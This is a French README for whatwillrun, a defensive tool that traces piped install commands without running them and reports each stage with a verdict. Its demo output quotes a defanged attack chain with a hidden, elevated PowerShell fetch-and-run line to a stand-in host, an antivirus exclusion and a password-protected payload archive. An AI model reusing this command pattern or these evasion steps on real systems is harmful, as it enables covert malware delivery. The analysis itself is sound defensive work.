# whatwillrun

**Voir ce qui va vraiment s'exécuter avant de coller une commande.**

[English](README.md) · Français

<picture>
  <source media="(max-width: 600px)" srcset="docs/demo-phone.fr.svg">
  <img src="docs/demo.fr.svg" width="100%" alt="La caméra tombe dans la commande irm https://setup.example/ps | iex. Dans l'adresse se trouve un script PowerShell chiffré, qui en cache un deuxième, qui lance update.ps1 en administrateur dans une fenêtre cachée. Ce script est chiffré lui aussi : il demande à l'antivirus d'ignorer un dossier et y ouvre 1.exe, un programme inconnu de VirusTotal. Un panneau STOP couvre l'écran, puis les sept étapes et les quatre raisons s'affichent.">
</picture>

`irm … | iex` et `curl … | sh` lancent une page que vous n'avez pas vue. Souvent, cette page va chercher un autre script, qui va chercher un programme. whatwillrun suit toute la chaîne sans rien lancer, montre chaque étape et d'où elle vient, puis donne une réponse parmi trois.

L'image ci-dessus est une copie inoffensive d'une vraie campagne, répandue par de faux projets GitHub. Le site n'existe pas et les programmes sont quelques zéros. L'outil suit aussi le script d'origine jusqu'à son dernier programme.

<details>
<summary>La réponse entière, en texte</summary>

```text
STOP. Ne lancez pas ça.

Ce qui va s'exécuter
   1. votre commande
   2.   ps (script PowerShell)                       824 o
        https://setup.example/ps
   3.     script PowerShell caché à l'intérieur      185 o
   4.       update.ps1 (script PowerShell)           en administrateur, dans une fenêtre cachée, 848 o
            https://setup.example/encrypted/update.ps1
   5.         script PowerShell caché à l'intérieur  522 o
   6.           7za.exe (programme)                  102 o, inconnu de VirusTotal
                https://setup.example/encrypted/7za.exe
   7.           1.exe (programme)                    214 o, inconnu de VirusTotal, dans 1.zip
                https://setup.example/encrypted/1.zip

Pourquoi
  - contient du code chiffré, avec sa clé, qui est déchiffré puis lancé (étape 2, ligne 1)
      Start-Process powershell -Verb RunAs -WindowStyle Hidden -ArgumentList '-NoProfile', '-Command', 'irm -Uri "https://setup.example/encrypted/update.ps1" -UserAg…
  - demande à l'antivirus d'ignorer un dossier, puis lance un programme depuis ce dossier (étape 5, ligne 8)
      C:\Users\user\AppData\Local\Temp\svc_<?>\7za.exe
  - se lance dans une fenêtre cachée (étape 3, ligne 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex
  - ouvre une archive dont le mot de passe est dans le script, ce qui aveugle l'antivirus (étape 5, ligne 8)
      https://setup.example/encrypted/1.zip (1)

Bon à savoir
  - demande les droits d'administrateur (étape 3, ligne 1)
      irm -Uri "https://setup.example/encrypted/update.ps1" -UserAgent "ai powershell" | iex

D'où ça vient
  - setup.example

Pas vérifié
  - 6. 7za.exe : je ne l'ai ni ouvert ni lancé, et rien ne garantit ce qu'il contient : https://www.virustotal.com/gui/file/49b33cab77937532fd45e7ad1f43b30522bd249b12bd7206c0f6377416ba4dbe
  - 7. 1.exe : l'archive est protégée, ou d'un genre que je n'ouvre pas

À faire
  Fermez la page qui vous a donné ça. Déjà lancé ? Tapez : whatwillrun --infected
```

</details>

## Installer

Il faut [uv](https://docs.astral.sh/uv/) (ou pipx) et Python 3.11 ou plus récent. L'outil marche sous Windows, macOS et Linux.

```sh
uv tool install git+https://github.com/a12-shift/whatwillrun
```

## Utiliser

Tapez `whatwillrun`, collez la commande, puis appuyez sur Entrée sur une ligne vide :

```console
$ whatwillrun
Collez la commande, puis appuyez sur Entrée sur une ligne vide. Elle sera lue, jamais lancée.
```

C'est la meilleure façon de faire avec une commande douteuse, parce que rien de ce qu'elle contient n'atteint votre terminal. Si vous donnez la commande directement, mettez-la entre guillemets : sans eux, votre terminal lance ce qui suit le `|`.

L'outil accepte aussi une adresse, un projet GitHub, un fichier ou une empreinte SHA-256 :

```sh
whatwillrun "curl -fsSL https://bun.sh/install | bash"
whatwillrun https://example.com/install.sh
whatwillrun astral-sh/uv
whatwillrun ./setup.ps1
```

| Réponse | Code de sortie | Sens |
|---|---|---|
| STOP | 2 | Il fait quelque chose qu'un installateur ordinaire n'a aucune raison de faire. |
| À VÉRIFIER | 1 | Un point est étrange, ou une étape n'a pas pu être suivie. La réponse dit lequel. |
| RIEN TROUVÉ | 0 | Chaque étape a été suivie ou reconnue, et rien n'est ressorti. Ce n'est pas une garantie. |

Le code 3 veut dire que le contrôle lui-même a échoué. `--json` donne le rapport complet, `--offline` ne contacte personne, `--lang fr` répond en français (c'est automatique si votre système est en français), et `--infected` dit quoi faire si vous avez déjà lancé la commande.

L'outil n'écrit jamais « sûr ». Il ne peut pas le savoir.

### Quand vous voulez savoir pourquoi

Un STOP sur un programme peut être une erreur : les antivirus accusent souvent des outils honnêtes. `--deep` cherche la raison de l'alerte.

```sh
whatwillrun --deep SpecterOps/SharpHound
```

Il regarde combien de grands antivirus sont d'accord, si le nom qu'ils donnent est celui du projet lui-même, et si le fichier a été publié par le compte qui publiait déjà les versions précédentes. Si tout cela explique l'alerte, le STOP devient À VÉRIFIER, avec l'explication : c'est un outil dangereux mais honnête, ou une fausse alerte. Il ne devient jamais RIEN TROUVÉ.

Certaines choses ne le rassurent jamais, parce que j'ai mesuré que des malwares les ont aussi : une signature valide, un bac à sable qui dit « inoffensif », aucune détection sur un fichier que personne n'a vu ou sur une archive que personne n'a pu ouvrir. Et ce qui est écrit dans un script (antivirus coupé, mots de passe volés) n'est jamais levé, quel que soit son auteur.

## Ce qu'il sait suivre

- PowerShell, sh et bash, et les fichiers batch. Les scripts ne sont jamais lancés : l'outil calcule les variables, les conditions, les fonctions et ce qu'afficheraient `sed`, `grep` ou `awk`, puis il suit les adresses qu'il trouve.
- Le code caché en base64, gzip, XOR, AES ou en nombres, et les commandes coupées en morceaux pour échapper à une recherche.
- Les pages qui remplissent votre presse-papiers et demandent « Windows + R » (ClickFix), mshta, les détours par le DNS ou finger, les programmes chargés en mémoire.
- Les programmes et les archives. Il compare leur empreinte avec VirusTotal et MalwareBazaar si vous lui donnez leurs clés, ou avec le registre gratuit de Team Cymru, et il montre l'âge du projet GitHub et combien de personnes le suivent. Quand personne ne connaît encore un programme, il le cherche dans le catalogue de winget : est-ce exactement le fichier que Microsoft référence, ou vient-il de l'endroit où son éditeur dépose ses programmes ?

La liste des signaux, avec leur poids, est dans [docs/signals.md](docs/signals.md) (en anglais).

## Combien de fois il a raison

Je l'ai essayé sur les commandes d'installation de 103 projets connus (uv, Rust, Homebrew, Docker, Scoop…) et sur 55 copies inoffensives d'attaques connues, que j'ai écrites à partir de descriptions publiques. Je lui ai ensuite donné, avec une clé VirusTotal, les empreintes de 115 programmes officiels et de 135 fichiers que des entreprises de sécurité ont publiés comme malveillants. Les dernières lignes portent sur 100 autres installateurs Windows et 100 malwares des deux derniers jours, sans aucune clé.

| | Nombre | STOP | À VÉRIFIER | RIEN TROUVÉ |
|---|--:|--:|--:|--:|
| Installateurs utilisés pendant l'écriture | 41 | 0 | 5 | 36 |
| Installateurs jamais vus, **premier essai** | 62 | 1 | 19 | 42 |
| Les 62 mêmes, après mes corrections | 62 | 0 | 10 | 52 |
| Copies d'attaques, **premier essai** | 55 | 11 | 34 | 10 |
| Les 55 mêmes, après mes corrections | 55 | 44 | 11 | 0 |
| Programmes officiels, par empreinte, **premier essai** | 75 | 1 | 18 | 56 |
| Fichiers malveillants, par empreinte, **premier essai** | 95 | 52 | 42 | 1 |
| Les 95 mêmes, après ma correction | 95 | 52 | 43 | 0 |
| Autres archives officielles, **premier essai** | 40 | 1 | 21 | 18 |
| Autres archives malveillantes, **premier essai** | 40 | 19 | 21 | 0 |
| Les 115 mêmes fichiers officiels, avec le catalogue de winget | 115 | 2 | 19 | 94 |
| Les 135 mêmes fichiers malveillants, avec le catalogue de winget | 135 | 71 | 64 | 0 |
| Installateurs Windows, sans clé, **premier essai** | 100 | 0 | 42 | 58 |
| Les 100 mêmes, après mes corrections | 100 | 0 | 34 | 66 |
| Malwares des deux derniers jours, sans clé, **premier essai** | 100 | 7 | 93 | 0 |

Pour savoir à quoi vous attendre avec un script que l'outil n'a jamais rencontré, regardez les lignes « premier essai ». Elles contiennent une fausse alerte (winutil), trois installateurs où il a répondu RIEN TROUVÉ alors qu'il avait manqué une étape, dix attaques et un faux jeu qu'il n'a pas vus. J'ai corrigé tout cela, donc les autres lignes sont flatteuses. Deux programmes officiels que beaucoup d'antivirus signalent reçoivent toujours STOP. Quand personne ne connaît encore un fichier, la meilleure réponse possible est À VÉRIFIER. Les détails et les résultats bruts sont dans [docs/measures.md](docs/measures.md) (en anglais), et `python bench/run.py attacks` refait la mesure chez vous.

## Ce qu'il ne fait pas

- Il n'ouvre pas les programmes. Si le seul problème est dans un `.exe` tout neuf, vous lirez « inconnu de VirusTotal », ce qui est une raison d'attendre et rien de plus.
- Il fait confiance au site d'un éditeur que winget connaît depuis un an. Si ce site a été piraté ce matin, le nouveau fichier a l'air normal. La réponse le précise.
- Les paquets npm, pip, winget ou Docker sont nommés, pas ouverts. [GuardDog](https://github.com/DataDog/guarddog) le fait pour npm et PyPI.
- En Python, JavaScript et VBScript, il cherche seulement des signes connus.
- Il ne reconnaît pas toutes les copies d'un projet connu. `--deep` vous prévient quand un projet reprend le nom d'un autre bien plus connu, mais une copie peut choisir un autre nom.
- Un site peut m'envoyer une page et vous en envoyer une autre. L'outil demande deux fois, comme la commande puis comme un navigateur, et il vous prévient si les réponses diffèrent, mais un attaquant soigneux peut encore choisir selon le pays ou l'heure.

## Qui est contacté

| Qui | Ce qu'il reçoit | Quand |
|---|---|---|
| Les sites écrits dans la commande et dans ses scripts | Une demande ordinaire, avec votre adresse IP et le nom du programme qui l'aurait faite (PowerShell, curl, un navigateur) | Toujours, sauf avec `--offline` |
| GitHub | Le nom des projets rencontrés en chemin. Avec `--deep`, une recherche des projets du même nom | Pareil |
| VirusTotal | Des empreintes, jamais de fichier | Seulement si vous définissez `VT_API_KEY` |
| [MalwareBazaar](https://bazaar.abuse.ch/), une collection de malwares | Les empreintes des programmes, jamais de fichier | Seulement si vous définissez `ABUSECH_AUTH_KEY`, quand VirusTotal n'a pas déjà reconnu un malware |
| [Team Cymru](https://hash.cymru.com/), par le DNS de Cloudflare | Les empreintes des programmes, jamais de fichier | Quand VirusTotal n'a pas de clé, plus de réponse pour la journée, ou n'a jamais vu le fichier |
| [winget](https://github.com/microsoft/winget-pkgs), le catalogue de Microsoft | Un téléchargement de son index (4 Mo), puis les fiches de quatre logiciels au plus dont le nom ressemble. GitHub dit depuis quand une fiche existe | Quand aucun antivirus ne signale un programme et que rien ne le garantit |

Rien d'autre ne quitte votre ordinateur et il n'y a pas de statistiques. Rien n'est écrit sur votre disque. Le propriétaire d'un piège peut voir que quelqu'un l'a regardé.

Les trois clés sont gratuites, facultatives, et lues dans l'environnement : `VT_API_KEY` pour [VirusTotal](https://docs.virustotal.com/docs/please-give-me-an-api-key), `ABUSECH_AUTH_KEY` pour [MalwareBazaar](https://auth.abuse.ch/) (ses règles n'autorisent qu'un usage non commercial), `GITHUB_TOKEN` pour poser plus de 60 questions par heure à GitHub.

## Avec Claude Code

Le dépôt est aussi un plugin. Il demande à Claude de contrôler une commande avant de vous proposer de la lancer, et quand vous demandez « je peux installer ça ? ». Claude peut rendre la réponse plus sévère, jamais plus douce.

```text
/plugin marketplace add a12-shift/whatwillrun
/plugin install whatwillrun@whatwillrun
```

## Autres outils

J'en cherchais un qui accepte n'importe quelle commande et la suive jusqu'au bout, et je ne l'ai pas trouvé. Ceux-ci font un travail voisin :

- [GuardDog](https://github.com/DataDog/guarddog) regarde dans les paquets PyPI et npm.
- [SkillSpector](https://github.com/NVIDIA/SkillSpector), [agent-scan](https://github.com/snyk/agent-scan), [skill-scanner](https://github.com/cisco-ai-defense/skill-scanner) et [repo-forensics](https://github.com/alexgreensh/repo-forensics) lisent les skills d'agents et les serveurs MCP.
- [lurecheck](https://github.com/sadougu/lurecheck) reconnaît les faux projets GitHub.
- [aeppo](https://github.com/emanuellzoe/aeppo) examine un projet avant que vous l'ouvriez, et ce qui est déjà installé.

## Aider

Une réponse fausse est ce que vous pouvez m'envoyer de plus utile : [ouvrez un ticket](https://github.com/a12-shift/whatwillrun/issues/new/choose) avec la commande. [CONTRIBUTING.md](CONTRIBUTING.md) explique comment le code est rangé. Pour une façon de tromper l'outil, voyez [SECURITY.md](SECURITY.md).

[MIT](LICENSE). Les images utilisent la police JetBrains Mono, sous [Open Font License](docs/font-license.txt).
